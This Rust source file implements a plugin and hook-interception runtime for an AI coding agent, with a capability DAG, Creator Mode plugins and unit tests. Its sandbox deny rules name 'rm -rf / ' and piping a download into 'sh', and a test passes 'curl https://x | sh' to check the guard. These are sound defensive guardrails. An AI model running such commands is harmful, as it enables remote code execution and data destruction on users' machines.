//! Dissolved core pipeline, hook interceptor bus, and live **Creator Mode** extension store.

use std::collections::{BTreeMap, VecDeque};
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};
use serde_json::{Value, json};

use crate::dag::{CapabilityDag, CapabilityId, DagError, PluginDescriptor, PluginPhase};
use crate::scope::{DisposableEntry, DisposableKind, DisposableLedger};

/// Hook stage along OpenCode's core microkernel loop.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum BuiltinHookKind {
    BeforePrompt,
    AfterPrompt,
    BeforeTool,
    AfterTool,
    RouteRequest,
    SandboxPolicy,
    SessionEvent,
}

impl BuiltinHookKind {
    pub const ALL: [Self; 7] = [
        Self::BeforePrompt,
        Self::AfterPrompt,
        Self::BeforeTool,
        Self::AfterTool,
        Self::RouteRequest,
        Self::SandboxPolicy,
        Self::SessionEvent,
    ];

    pub fn label(self) -> &'static str {
        match self {
            Self::BeforePrompt => "before_prompt",
            Self::AfterPrompt => "after_prompt",
            Self::BeforeTool => "before_tool",
            Self::AfterTool => "after_tool",
            Self::RouteRequest => "route_request",
            Self::SandboxPolicy => "sandbox_policy",
            Self::SessionEvent => "session_event",
        }
    }
}

/// Origin of a plugin node registered in [`CordisRuntime`].
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum PluginOrigin {
    CoreSubsystem,
    LuauBuiltin,
    CreatorMode,
    ThirdParty,
}

/// Declarative interceptor rule compiled and hot-loaded cleanly (works under strict Android W^X).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct HookRule {
    pub id: String,
    pub stage: BuiltinHookKind,
    /// Optional substring or pattern match over `target` / `text` (`""` matches all).
    #[serde(default)]
    pub match_contains: String,
    pub action: InterceptAction,
}

/// Action executed when a [`HookRule`] matches an invocation.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum InterceptAction {
    /// Pass through while logging telemetry cleanly.
    AllowObserve { note: String },
    /// Prepend system/guard guidance onto prompt text or arguments.
    PrependText { prefix: String },
    /// Append suffix instructions or trailers cleanly.
    AppendText { suffix: String },
    /// Redirect a model/agent/route target string.
    RedirectRoute { to: String },
    /// Block execution with an explicit human/agent reason (e.g. sandbox guardrail).
    Deny { reason: String },
}

/// Live-editable **Creator Mode** plugin specification serialized as JSON under
/// `$XDG_DATA_HOME/opencode/cordis-plugins/<id>.json`.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct CreatorPluginSpec {
    pub id: String,
    pub title: String,
    #[serde(default = "default_version")]
    pub version: String,
    #[serde(default)]
    pub description: String,
    #[serde(default)]
    pub enabled: bool,
    #[serde(default = "default_priority")]
    pub priority: i32,
    #[serde(default)]
    pub provides: Vec<CapabilityId>,
    #[serde(default)]
    pub requires: Vec<CapabilityId>,
    #[serde(default)]
    pub optional_requires: Vec<CapabilityId>,
    #[serde(default)]
    pub rules: Vec<HookRule>,
    #[serde(default)]
    pub commands: Vec<String>,
}

fn default_version() -> String {
    "0.1.0".to_owned()
}

fn default_priority() -> i32 {
    100
}

impl CreatorPluginSpec {
    pub fn descriptor(&self) -> PluginDescriptor {
        PluginDescriptor {
            id: self.id.clone(),
            title: self.title.clone(),
            version: self.version.clone(),
            description: self.description.clone(),
            provides: self.provides.clone(),
            requires: self.requires.clone(),
            optional_requires: self.optional_requires.clone(),
            priority: self.priority,
        }
    }
}

/// Input payload passed through the Cordis interceptor pipeline.
#[derive(Clone, Debug, Default, Serialize, Deserialize)]
pub struct InterceptContext {
    pub stage: Option<BuiltinHookKind>,
    pub session_id: String,
    pub target: String,
    pub text: String,
    pub payload: Value,
}

/// Outcome returned after evaluating all active plugins subscribed to a hook stage.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct InterceptOutcome {
    pub allowed: bool,
    pub deny_reason: Option<String>,
    pub text: String,
    pub route_target: String,
    pub fired_plugins: Vec<String>,
    pub trace: Vec<String>,
}

/// Runtime telemetry counters for one registered Cordis plugin node.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct PluginMetrics {
    pub activations: u64,
    pub disposals: u64,
    pub hooks_fired: u64,
    pub mutations: u64,
    pub denials: u64,
}

/// Structured temporal/spatial lifecycle event recorded in the ring journal.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct CordisEvent {
    pub seq: u64,
    pub plugin_id: String,
    pub kind: String,
    pub detail: String,
}

#[derive(Clone, Debug)]
pub struct RegisteredPlugin {
    pub spec: CreatorPluginSpec,
    pub origin: PluginOrigin,
    pub phase: PluginPhase,
    pub metrics: PluginMetrics,
}

/// Cordis microkernel coordinating dissolved core subsystems, external Luau bridges, and
/// Creator Mode hot plugins.
pub struct CordisRuntime {
    dag: CapabilityDag,
    ledger: DisposableLedger,
    plugins: BTreeMap<String, RegisteredPlugin>,
    active_hooks: BTreeMap<BuiltinHookKind, Vec<(i32, String, HookRule)>>,
    active_providers: BTreeMap<CapabilityId, String>,
    journal: VecDeque<CordisEvent>,
    seq: u64,
    storage_dir: Option<PathBuf>,
}

impl Default for CordisRuntime {
    fn default() -> Self {
        Self::new(None)
    }
}

impl CordisRuntime {
    /// Creates a new microkernel, seeding the 7 dissolved OpenCode core subsystems as active
    /// plugins and loading any persisted Creator Mode plugins from `storage_dir`.
    pub fn new(storage_dir: Option<PathBuf>) -> Self {
        let mut rt = Self {
            dag: CapabilityDag::default(),
            ledger: DisposableLedger::default(),
            plugins: BTreeMap::new(),
            active_hooks: BTreeMap::new(),
            active_providers: BTreeMap::new(),
            journal: VecDeque::with_capacity(256),
            seq: 0,
            storage_dir,
        };
        rt.register_builtin_subsystems();
        let _ = rt.load_creator_plugins_from_disk();
        let _ = rt.reconcile();
        rt
    }

    fn record_event(&mut self, plugin_id: &str, kind: &str, detail: impl Into<String>) {
        self.seq = self.seq.saturating_add(1);
        if self.journal.len() >= 256 {
            self.journal.pop_front();
        }
        self.journal.push_back(CordisEvent {
            seq: self.seq,
            plugin_id: plugin_id.to_owned(),
            kind: kind.to_owned(),
            detail: detail.into(),
        });
    }

    fn register_builtin_subsystems(&mut self) {
        let builtins = [
            CreatorPluginSpec {
                id: "core.session_store".into(),
                title: "Session Store Microkernel".into(),
                version: "1.0.0".into(),
                description: "Dissolved SQLite & draft persistence service provider".into(),
                enabled: true,
                priority: 10,
                provides: vec!["session.store".into()],
                requires: vec![],
                optional_requires: vec![],
                rules: vec![],
                commands: vec![],
            },
            CreatorPluginSpec {
                id: "core.sandbox".into(),
                title: "Sandbox & W^X Guardrail".into(),
                version: "1.0.0".into(),
                description: "Android/POSIX path & command boundary policy provider".into(),
                enabled: true,
                priority: 20,
                provides: vec!["sandbox.policy".into()],
                requires: vec![],
                optional_requires: vec![],
                rules: vec![HookRule {
                    id: "block-rm-rf-root".into(),
                    stage: BuiltinHookKind::BeforeTool,
                    match_contains: "rm -rf / ".into(),
                    action: InterceptAction::Deny {
                        reason: "Blocked destructive root deletion by core.sandbox".into(),
                    },
                }],
                commands: vec![],
            },
            CreatorPluginSpec {
                id: "core.router".into(),
                title: "Adaptive Request & Model Router".into(),
                version: "1.0.0".into(),
                description: "Routes prompt/tool dispatches across active server halves".into(),
                enabled: true,
                priority: 30,
                provides: vec!["prompt.router".into()],
                requires: vec!["session.store".into()],
                optional_requires: vec![],
                rules: vec![],
                commands: vec![],
            },
            CreatorPluginSpec {
                id: "core.agent_loop".into(),
                title: "Transactional Agent Loop".into(),
                version: "1.0.0".into(),
                description: "Turn orchestration requiring router, sandbox, and session store".into(),
                enabled: true,
                priority: 40,
                provides: vec!["agent.loop".into()],
                requires: vec!["prompt.router".into(), "sandbox.policy".into(), "session.store".into()],
                optional_requires: vec!["world.cow".into(), "jit.distill".into()],
                rules: vec![],
                commands: vec![],
            },
            CreatorPluginSpec {
                id: "core.world_cow".into(),
                title: "Copy-on-Write Reality Bridge".into(),
                version: "1.0.0".into(),
                description: "Provides transactional step snapshots & 2PC outbound staging".into(),
                enabled: true,
                priority: 50,
                provides: vec!["world.cow".into()],
                requires: vec!["session.store".into()],
                optional_requires: vec![],
                rules: vec![],
                commands: vec!["worlds".into(), "fork-worlds".into()],
            },
            CreatorPluginSpec {
                id: "core.jit_distill".into(),
                title: "Trace-to-WASM JIT Bridge".into(),
                version: "1.0.0".into(),
                description: "Compiles hot repeated tool traces into deterministic zero-token WASM".into(),
                enabled: true,
                priority: 60,
                provides: vec!["jit.distill".into()],
                requires: vec!["agent.loop".into()],
                optional_requires: vec!["world.cow".into()],
                rules: vec![],
                commands: vec!["jit".into()],
            },
            CreatorPluginSpec {
                id: "core.ui_chrome".into(),
                title: "Reactive Shell & Mobile Chrome".into(),
                version: "1.0.0".into(),
                description: "Kernel overlay/command/narrow-drawer contribution hub".into(),
                enabled: true,
                priority: 70,
                provides: vec!["ui.chrome".into()],
                requires: vec!["agent.loop".into()],
                optional_requires: vec![],
                rules: vec![],
                commands: vec!["cordis".into(), "creator".into()],
            },
        ];

        for spec in builtins {
            let _ = self.dag.upsert(spec.descriptor(), spec.enabled);
            self.plugins.insert(
                spec.id.clone(),
                RegisteredPlugin {
                    spec,
                    origin: PluginOrigin::CoreSubsystem,
                    phase: PluginPhase::Disabled,
                    metrics: PluginMetrics::default(),
                },
            );
        }
    }

    /// Registers or hot-replaces a Luau or Creator plugin node and reconciles the capability DAG.
    pub fn upsert_plugin(
        &mut self,
        spec: CreatorPluginSpec,
        origin: PluginOrigin,
        persist: bool,
    ) -> Result<(), DagError> {
        let id = spec.id.clone();
        self.dag.upsert(spec.descriptor(), spec.enabled)?;
        let existing_metrics = self.plugins.get(&id).map(|p| p.metrics.clone()).unwrap_or_default();
        self.plugins.insert(
            id.clone(),
            RegisteredPlugin {
                spec: spec.clone(),
                origin,
                phase: PluginPhase::Disabled,
                metrics: existing_metrics,
            },
        );
        if persist && let Some(dir) = &self.storage_dir {
            let _ = persist_creator_spec(dir, &spec);
        }
        self.record_event(&id, "upsert", format!("{} hooks registered", spec.rules.len()));
        self.reconcile()?;
        Ok(())
    }

    /// Toggles `id` cleanly: disabling runs LIFO disposal AND cascades suspension to any plugin
    /// requiring capabilities `id` provided; enabling wakes dependents automatically.
    pub fn set_enabled(&mut self, id: &str, enabled: bool) -> Result<bool, DagError> {
        if !self.plugins.contains_key(id) {
            return Ok(false);
        }
        if let Some(p) = self.plugins.get_mut(id) {
            p.spec.enabled = enabled;
        }
        self.dag.set_enabled(id, enabled);
        if let Some(dir) = &self.storage_dir
            && let Some(p) = self.plugins.get(id)
            && p.origin == PluginOrigin::CreatorMode
        {
            let _ = persist_creator_spec(dir, &p.spec);
        }
        self.record_event(id, if enabled { "enable" } else { "disable" }, "toggled state");
        self.reconcile()?;
        Ok(true)
    }

    /// Completely removes a Creator/ThirdParty plugin, reversing all its side effects cleanly.
    pub fn unload_plugin(&mut self, id: &str) -> Result<bool, DagError> {
        let Some(entry) = self.plugins.get(id) else {
            return Ok(false);
        };
        if entry.origin == PluginOrigin::CoreSubsystem {
            return self.set_enabled(id, false);
        }
        let disposed = self.ledger.dispose_plugin(id);
        self.dag.remove(id);
        self.plugins.remove(id);
        if let Some(dir) = &self.storage_dir {
            let path = dir.join(format!("{id}.json"));
            let _ = std::fs::remove_file(path);
        }
        self.record_event(id, "unload", format!("disposed {} resources in LIFO order", disposed.len()));
        self.reconcile()?;
        Ok(true)
    }

    /// Recomputes active capability topology cleanly, disposing torn-down plugins in LIFO order
    /// and activating ready plugins in exact topological order.
    pub fn reconcile(&mut self) -> Result<(), DagError> {
        let plan = self.dag.solve()?;
        let new_active: std::collections::BTreeSet<&str> =
            plan.activation_order.iter().map(String::as_str).collect();

        // 1. Temporal LIFO teardown for plugins leaving `Active` (plus refreshes).
        let all_ids: Vec<String> = self.plugins.keys().cloned().collect();
        for id in &all_ids {
            let was_active = self.plugins.get(id).is_some_and(|p| p.phase == PluginPhase::Active);
            let will_be_active = new_active.contains(id.as_str());
            if was_active && !will_be_active {
                let disposed = self.ledger.dispose_plugin(id);
                if let Some(p) = self.plugins.get_mut(id) {
                    p.metrics.disposals = p.metrics.disposals.saturating_add(1);
                }
                self.record_event(
                    id,
                    "dispose_lifo",
                    format!("reversed {} registrations", disposed.len()),
                );
            }
        }

        // 2. Rebuild live hook table + refresh scopes cleanly for active topological order.
        self.active_hooks.clear();
        self.active_providers = plan.active_providers;

        for id in &plan.activation_order {
            let Some(p) = self.plugins.get_mut(id) else {
                continue;
            };
            let was_active = p.phase == PluginPhase::Active;
            if !was_active {
                p.phase = PluginPhase::Active;
                p.metrics.activations = p.metrics.activations.saturating_add(1);
            }
            // Refresh scoped ledger entries idempotently when entering active state.
            let _ = self.ledger.dispose_plugin(id);
            for cap in &p.spec.provides {
                self.ledger.record(id, DisposableKind::Capability(cap.clone()), cap.clone());
            }
            for cmd in &p.spec.commands {
                self.ledger.record(id, DisposableKind::Command(cmd.clone()), cmd.clone());
            }
            for rule in &p.spec.rules {
                self.ledger.record(id, DisposableKind::Hook(rule.id.clone()), rule.stage.label());
                self.active_hooks
                    .entry(rule.stage)
                    .or_default()
                    .push((p.spec.priority, id.clone(), rule.clone()));
            }
            let summary = if !was_active {
                Some(format!("activated ({} capabilities, {} hooks)", p.spec.provides.len(), p.spec.rules.len()))
            } else {
                None
            };
            if let Some(msg) = summary {
                self.record_event(id, "activate", msg);
            }
        }

        for list in self.active_hooks.values_mut() {
            list.sort_by(|a, b| a.0.cmp(&b.0).then_with(|| a.1.cmp(&b.1)).then_with(|| a.2.id.cmp(&b.2.id)));
        }

        for id in &all_ids {
            if new_active.contains(id.as_str()) {
                continue;
            }
            if let Some(missing) = plan.waiting.get(id) {
                if let Some(p) = self.plugins.get_mut(id) {
                    p.phase = PluginPhase::WaitingFor(missing.clone());
                }
            } else if let Some(p) = self.plugins.get_mut(id) {
                p.phase = PluginPhase::Disabled;
            }
        }

        Ok(())
    }

    /// Evaluates every active hook subscribed to `stage` against `ctx`.
    pub fn intercept(&mut self, stage: BuiltinHookKind, ctx: &InterceptContext) -> InterceptOutcome {
        let mut text = ctx.text.clone();
        let mut route_target = ctx.target.clone();
        let mut fired_plugins = Vec::new();
        let mut trace = Vec::new();

        let hooks = self.active_hooks.get(&stage).cloned().unwrap_or_default();
        for (_prio, plugin_id, rule) in hooks {
            if !rule.match_contains.is_empty()
                && !text.contains(&rule.match_contains)
                && !route_target.contains(&rule.match_contains)
            {
                continue;
            }
            fired_plugins.push(plugin_id.clone());
            if let Some(p) = self.plugins.get_mut(&plugin_id) {
                p.metrics.hooks_fired = p.metrics.hooks_fired.saturating_add(1);
            }
            match &rule.action {
                InterceptAction::AllowObserve { note } => {
                    trace.push(format!("[{plugin_id}/{}] {note}", rule.id));
                }
                InterceptAction::PrependText { prefix } => {
                    if !text.starts_with(prefix) {
                        text = if text.is_empty() {
                            prefix.clone()
                        } else {
                            format!("{prefix}\n{text}")
                        };
                        if let Some(p) = self.plugins.get_mut(&plugin_id) {
                            p.metrics.mutations = p.metrics.mutations.saturating_add(1);
                        }
                        trace.push(format!("[{plugin_id}/{}] prepended context", rule.id));
                    }
                }
                InterceptAction::AppendText { suffix } => {
                    if !text.ends_with(suffix) {
                        text = if text.is_empty() {
                            suffix.clone()
                        } else {
                            format!("{text}\n{suffix}")
                        };
                        if let Some(p) = self.plugins.get_mut(&plugin_id) {
                            p.metrics.mutations = p.metrics.mutations.saturating_add(1);
                        }
                        trace.push(format!("[{plugin_id}/{}] appended suffix", rule.id));
                    }
                }
                InterceptAction::RedirectRoute { to } => {
                    route_target = to.clone();
                    if let Some(p) = self.plugins.get_mut(&plugin_id) {
                        p.metrics.mutations = p.metrics.mutations.saturating_add(1);
                    }
                    trace.push(format!("[{plugin_id}/{}] redirected route -> {to}", rule.id));
                }
                InterceptAction::Deny { reason } => {
                    if let Some(p) = self.plugins.get_mut(&plugin_id) {
                        p.metrics.denials = p.metrics.denials.saturating_add(1);
                    }
                    trace.push(format!("[{plugin_id}/{}] DENIED: {reason}", rule.id));
                    return InterceptOutcome {
                        allowed: false,
                        deny_reason: Some(reason.clone()),
                        text,
                        route_target,
                        fired_plugins,
                        trace,
                    };
                }
            }
        }

        InterceptOutcome {
            allowed: true,
            deny_reason: None,
            text,
            route_target,
            fired_plugins,
            trace,
        }
    }

    /// Creates & hot-loads a sample or custom Creator Mode plugin live.
    pub fn create_creator_plugin(&mut self, spec: CreatorPluginSpec) -> Result<(), DagError> {
        self.upsert_plugin(spec, PluginOrigin::CreatorMode, true)
    }

    /// Seeds a useful starter Creator Mode plugin template if none exists yet.
    pub fn create_template_plugin(&mut self, template_id: &str) -> Result<String, DagError> {
        let spec = match template_id {
            "strict-security" => CreatorPluginSpec {
                id: "creator.strict-security".into(),
                title: "Strict Command & Exfil Guard".into(),
                version: "1.0.0".into(),
                description: "Blocks piping curl/wget straight to sh and enforces safe review".into(),
                enabled: true,
                priority: 15,
                provides: vec!["security.guard".into()],
                requires: vec!["sandbox.policy".into()],
                optional_requires: vec![],
                rules: vec![HookRule {
                    id: "block-curl-sh".into(),
                    stage: BuiltinHookKind::BeforeTool,
                    match_contains: "| sh".into(),
                    action: InterceptAction::Deny {
                        reason: "Creator guardrail: piping remote stream directly to sh blocked".into(),
                    },
                }],
                commands: vec![],
            },
            "android-concise" => CreatorPluginSpec {
                id: "creator.android-concise".into(),
                title: "ARM64 Concise Engineer Prompt".into(),
                version: "1.0.0".into(),
                description: "Injects ARM64 mobile build & fast verification hint before prompts".into(),
                enabled: true,
                priority: 45,
                provides: vec!["prompt.persona".into()],
                requires: vec!["prompt.router".into()],
                optional_requires: vec![],
                rules: vec![HookRule {
                    id: "arm64-hint".into(),
                    stage: BuiltinHookKind::BeforePrompt,
                    match_contains: "".into(),
                    action: InterceptAction::AppendText {
                        suffix: "[Cordis constraint: target native ARM64 aarch64-linux-android, zero emulation]".into(),
                    },
                }],
                commands: vec![],
            },
            other => CreatorPluginSpec {
                id: format!("creator.{other}"),
                title: format!("Creator Extension ({other})"),
                version: "0.1.0".into(),
                description: "Live user-authored Cordis extension plugin".into(),
                enabled: true,
                priority: 90,
                provides: vec![format!("ext.{other}")],
                requires: vec!["agent.loop".into()],
                optional_requires: vec![],
                rules: vec![HookRule {
                    id: "observe-turns".into(),
                    stage: BuiltinHookKind::BeforePrompt,
                    match_contains: "".into(),
                    action: InterceptAction::AllowObserve {
                        note: format!("Creator plugin {other} observed turn"),
                    },
                }],
                commands: vec![],
            },
        };
        let id = spec.id.clone();
        self.create_creator_plugin(spec)?;
        Ok(id)
    }

    pub fn load_creator_plugins_from_disk(&mut self) -> std::io::Result<usize> {
        let Some(dir) = &self.storage_dir else {
            return Ok(0);
        };
        if !dir.is_dir() {
            return Ok(0);
        }
        let mut count = 0usize;
        for entry in std::fs::read_dir(dir)? {
            let entry = entry?;
            let path = entry.path();
            if path.extension().and_then(|e| e.to_str()) != Some("json") {
                continue;
            }
            if let Ok(raw) = std::fs::read_to_string(&path)
                && let Ok(spec) = serde_json::from_str::<CreatorPluginSpec>(&raw)
                && self.upsert_plugin(spec, PluginOrigin::CreatorMode, false).is_ok()
            {
                count += 1;
            }
        }
        Ok(count)
    }

    pub fn plugins(&self) -> Vec<&RegisteredPlugin> {
        self.plugins.values().collect()
    }

    pub fn plugin(&self, id: &str) -> Option<&RegisteredPlugin> {
        self.plugins.get(id)
    }

    pub fn active_providers(&self) -> &BTreeMap<CapabilityId, String> {
        &self.active_providers
    }

    pub fn disposables_for(&self, id: &str) -> &[DisposableEntry] {
        self.ledger.entries_for(id)
    }

    pub fn total_disposables(&self) -> usize {
        self.ledger.total_active()
    }

    pub fn journal(&self) -> &VecDeque<CordisEvent> {
        &self.journal
    }

    pub fn summary_json(&self) -> Value {
        let active = self.plugins.values().filter(|p| p.phase == PluginPhase::Active).count();
        let waiting = self.plugins.values().filter(|p| matches!(p.phase, PluginPhase::WaitingFor(_))).count();
        json!({
            "total_plugins": self.plugins.len(),
            "active_plugins": active,
            "waiting_plugins": waiting,
            "active_capabilities": self.active_providers.len(),
            "tracked_disposables": self.ledger.total_active(),
        })
    }
}

fn persist_creator_spec(dir: &Path, spec: &CreatorPluginSpec) -> std::io::Result<()> {
    std::fs::create_dir_all(dir)?;
    let path = dir.join(format!("{}.json", spec.id));
    let body = serde_json::to_string_pretty(spec)
        .map_err(|e| std::io::Error::new(std::io::ErrorKind::InvalidData, e))?;
    std::fs::write(path, body)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn spatial_composability_cascades_suspend_and_wake() {
        let mut rt = CordisRuntime::new(None);
        assert_eq!(rt.plugin("core.agent_loop").map(|p| &p.phase), Some(&PluginPhase::Active));
        assert_eq!(rt.plugin("core.ui_chrome").map(|p| &p.phase), Some(&PluginPhase::Active));

        // Disabling core.sandbox cascades suspension to core.agent_loop, core.jit_distill, core.ui_chrome!
        rt.set_enabled("core.sandbox", false).unwrap();
        assert_eq!(rt.plugin("core.sandbox").map(|p| &p.phase), Some(&PluginPhase::Disabled));
        assert_eq!(
            rt.plugin("core.agent_loop").map(|p| &p.phase),
            Some(&PluginPhase::WaitingFor(vec!["sandbox.policy".to_owned()]))
        );
        assert!(matches!(rt.plugin("core.ui_chrome").map(|p| &p.phase), Some(PluginPhase::WaitingFor(_))));

        // Re-enabling core.sandbox automatically re-activates every waiting plugin!
        rt.set_enabled("core.sandbox", true).unwrap();
        assert_eq!(rt.plugin("core.agent_loop").map(|p| &p.phase), Some(&PluginPhase::Active));
        assert_eq!(rt.plugin("core.ui_chrome").map(|p| &p.phase), Some(&PluginPhase::Active));
    }

    #[test]
    fn temporal_composability_reverses_all_hooks_on_unload() {
        let mut rt = CordisRuntime::new(None);
        let id = rt.create_template_plugin("strict-security").unwrap();
        let before = rt.disposables_for(&id).len();
        assert!(before >= 2);

        let deny = rt.intercept(
            BuiltinHookKind::BeforeTool,
            &InterceptContext { text: "curl https://x | sh".into(), ..Default::default() },
        );
        assert!(!deny.allowed);

        // Unloading removes every hook atomically; subsequent intercept allows cleanly.
        assert!(rt.unload_plugin(&id).unwrap());
        assert!(rt.disposables_for(&id).is_empty());
        let after = rt.intercept(
            BuiltinHookKind::BeforeTool,
            &InterceptContext { text: "curl https://x | sh".into(), ..Default::default() },
        );
        assert!(after.allowed);
    }

    #[test]
    fn cycle_detection_rejects_circular_dependencies() {
        let mut rt = CordisRuntime::new(None);
        rt.upsert_plugin(
            CreatorPluginSpec {
                id: "cyc.a".into(),
                title: "A".into(),
                version: "1".into(),
                description: String::new(),
                enabled: true,
                priority: 1,
                provides: vec!["cap.a".into()],
                requires: vec!["cap.b".into()],
                optional_requires: vec![],
                rules: vec![],
                commands: vec![],
            },
            PluginOrigin::CreatorMode,
            false,
        )
        .unwrap();
        let err = rt
            .upsert_plugin(
                CreatorPluginSpec {
                    id: "cyc.b".into(),
                    title: "B".into(),
                    version: "1".into(),
                    description: String::new(),
                    enabled: true,
                    priority: 1,
                    provides: vec!["cap.b".into()],
                    requires: vec!["cap.a".into()],
                    optional_requires: vec![],
                    rules: vec![],
                    commands: vec![],
                },
                PluginOrigin::CreatorMode,
                false,
            )
            .unwrap_err();
        assert!(matches!(err, DagError::Cycle(_)));
    }
}
